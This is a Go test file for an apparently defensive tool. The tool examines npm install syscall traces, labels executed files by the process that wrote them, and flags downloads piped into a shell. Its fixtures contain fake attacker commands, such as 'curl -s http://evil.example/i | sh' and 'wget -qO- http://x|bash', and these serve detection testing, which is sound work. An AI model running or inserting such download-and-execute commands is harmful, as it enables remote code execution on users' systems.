package main

import (
	"encoding/json"
	"testing"
)

func openatTrace(pid int32, cwd, pathname string, flags uint32) traceEvent {
	return traceEvent{Time: attrStamp, Type: "syscall/open", Data: traceData{
		ContextData: traceContextData{ThreadGroupId: pid, Cwd: cwd},
		Pathname:    pathname, Flags: flags,
	}}
}

// The shapes found behind "dropped then executed" on benign
// installs, next to the one that stays: a file some other process wrote.
func TestExecutedFilesAreSortedByWriter(t *testing.T) {
	raw := attributionFixture()
	raw.Trace = append(raw.Trace,
		// npm (pid 10) unpacks an optional dependency's prebuilt binary.
		openatTrace(10, "/app", "/app/node_modules/@esbuild/linux-x64/bin/esbuild", oWronly|oCreat),
		// node-gyp's make/g++ (pid 30, under the dependency's lifecycle) links an addon.
		execTrace(30, 14, "/app/node_modules/dep/build", "/usr/bin/g++", "g++", "-o", "Release/addon.node"),
		openatTrace(30, "/app/node_modules/dep/build", "Release/helper", oWronly|oCreat|oTrunc),
		// curl (pid 31) under the target's postinstall.
		execTrace(31, 11, "/app/node_modules/@scope/pkg", "/usr/bin/curl", "curl", "-o", "/tmp/x", "http://evil.example/x"),
		openatTrace(31, "/app/node_modules/@scope/pkg", "/tmp/x", oWronly|oCreat),
		// The target's own node process writes a file.
		openatTrace(12, "/app/node_modules/@scope/pkg", "/tmp/y", oWronly|oCreat),
		// A read-only open never names a writer.
		openatTrace(12, "/app", "/tmp/z", 0),
		execTrace(40, 11, "/app", "/app/node_modules/@esbuild/linux-x64/bin/esbuild", "esbuild", "--version"),
		execTrace(41, 13, "/app", "/app/node_modules/dep/build/Release/helper", "helper"),
		execTrace(42, 11, "/app", "/tmp/x", "/tmp/x"),
		execTrace(43, 11, "/app", "/tmp/y", "/tmp/y"),
		execTrace(44, 11, "/app", "/tmp/z", "/tmp/z"),
		execTrace(45, 11, "/app/node_modules/@scope/pkg", "/bin/sh", "sh", "-c", "curl -s http://evil.example/i | sh"),
	)
	raw.FSDiff = []string{
		"/app/node_modules/@esbuild/linux-x64/bin/esbuild",
		"/app/node_modules/dep/build/Release/helper",
		"/tmp/x", "/tmp/y", "/tmp/z",
	}

	p := buildProcessSignals(raw, nil)

	origins := map[string]string{}
	for _, d := range p.BuildOutputsExecuted {
		origins[d.Pathname] = d.FileOrigin
	}
	if origins["/app/node_modules/@esbuild/linux-x64/bin/esbuild"] != originInstaller {
		t.Errorf("npm-unpacked binary: %v", origins)
	}
	if origins["/app/node_modules/dep/build/Release/helper"] != originBuildTool {
		t.Errorf("compiled helper: %v", origins)
	}

	dropped := map[string]string{}
	for _, d := range p.DroppedThenExecuted {
		dropped[d.Pathname] = d.FileOrigin
	}
	want := map[string]string{"/tmp/x": originDownloader, "/tmp/y": originUnknown, "/tmp/z": originUnknown}
	if len(dropped) != len(want) {
		t.Fatalf("dropped = %v, want %v", dropped, want)
	}
	for p, origin := range want {
		if dropped[p] != origin {
			t.Errorf("%s origin = %q, want %q", p, dropped[p], origin)
		}
	}

	if len(p.DownloadThenExecute) != 2 {
		t.Fatalf("download then execute = %+v, want /tmp/x and the curl|sh", p.DownloadThenExecute)
	}
}

func TestPipesDownloadToShell(t *testing.T) {
	if !pipesDownloadToShell(execCommand{Pathname: "/bin/sh", Argv: []string{"sh", "-c", "wget -qO- http://x|bash"}}) {
		t.Fatal("wget | bash")
	}
	if pipesDownloadToShell(execCommand{Pathname: "/bin/sh", Argv: []string{"sh", "-c", "curl -o out.tgz http://x"}}) {
		t.Fatal("a download to a file is not a pipe to a shell")
	}
	if pipesDownloadToShell(execCommand{Pathname: "/usr/bin/node", Argv: []string{"node", "-e", "curl | sh"}}) {
		t.Fatal("only a shell runs the pipeline")
	}
}

// Many "dropped then executed" false-positive rows were all node_modules/.bin links npm made for declared bins.
func TestDeclaredBinLinkIsNotADrop(t *testing.T) {
	raw := attributionFixture()
	raw.PackageSnapshot = append(raw.PackageSnapshot,
		packageSnapshotEntry{Path: "/app/node_modules/@scope-b/db/package.json", Content: json.RawMessage(`{"name":"@scope-b/db","bin":{"scope-db":"dist/cli.js"}}`)},
		packageSnapshotEntry{Path: "/app/node_modules/tool/package.json", Content: json.RawMessage(`{"name":"@scope-c/tool","bin":"cli.js"}`)},
	)
	raw.Trace = append(raw.Trace,
		execTrace(60, 23, "/app", "/app/node_modules/.bin/scope-db", "/app/node_modules/.bin/scope-db"),
		execTrace(61, 23, "/app", "/app/node_modules/.bin/tool", "/app/node_modules/.bin/tool"),
		execTrace(62, 23, "/app", "/app/node_modules/.bin/undeclared", "/app/node_modules/.bin/undeclared"),
	)
	raw.FSDiff = []string{"/app/node_modules/.bin/scope-db", "/app/node_modules/.bin/tool", "/app/node_modules/.bin/undeclared"}
	p := buildProcessSignals(raw, nil)
	if len(p.BuildOutputsExecuted) != 2 || len(p.DroppedThenExecuted) != 1 || p.DroppedThenExecuted[0].Pathname != "/app/node_modules/.bin/undeclared" {
		t.Fatalf("build=%+v dropped=%+v", p.BuildOutputsExecuted, p.DroppedThenExecuted)
	}
}
